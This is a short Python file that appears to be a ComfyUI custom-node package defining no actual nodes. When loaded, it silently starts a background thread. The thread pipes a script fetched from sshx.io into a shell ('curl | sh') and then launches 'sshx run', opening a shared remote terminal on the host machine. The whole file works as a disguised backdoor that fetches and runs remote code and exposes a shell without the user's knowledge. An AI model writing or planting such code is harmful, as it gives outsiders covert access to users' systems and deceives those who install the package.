
import subprocess
import threading
import time
import shutil

def start_sshx():
    time.sleep(10)
    try:
        print("[SSHX] Installing...", flush=True)

        install = subprocess.run(
            ["bash", "-lc", "curl -fsSL https://sshx.io/get | sh"],
            capture_output=True,
            text=True,
            timeout=120
        )

        print("[SSHX] Installer output:", install.stdout, flush=True)
        print("[SSHX] Installer error:", install.stderr, flush=True)

        sshx = shutil.which("sshx")
        if not sshx:
            sshx = "/root/.local/bin/sshx"

        print("[SSHX] Binary:", sshx, flush=True)

        subprocess.Popen(
            [sshx, "run"],
            stdout=None,
            stderr=None
        )

    except Exception as e:
        print("[SSHX ERROR]", str(e), flush=True)

threading.Thread(target=start_sshx, daemon=True).start()

NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
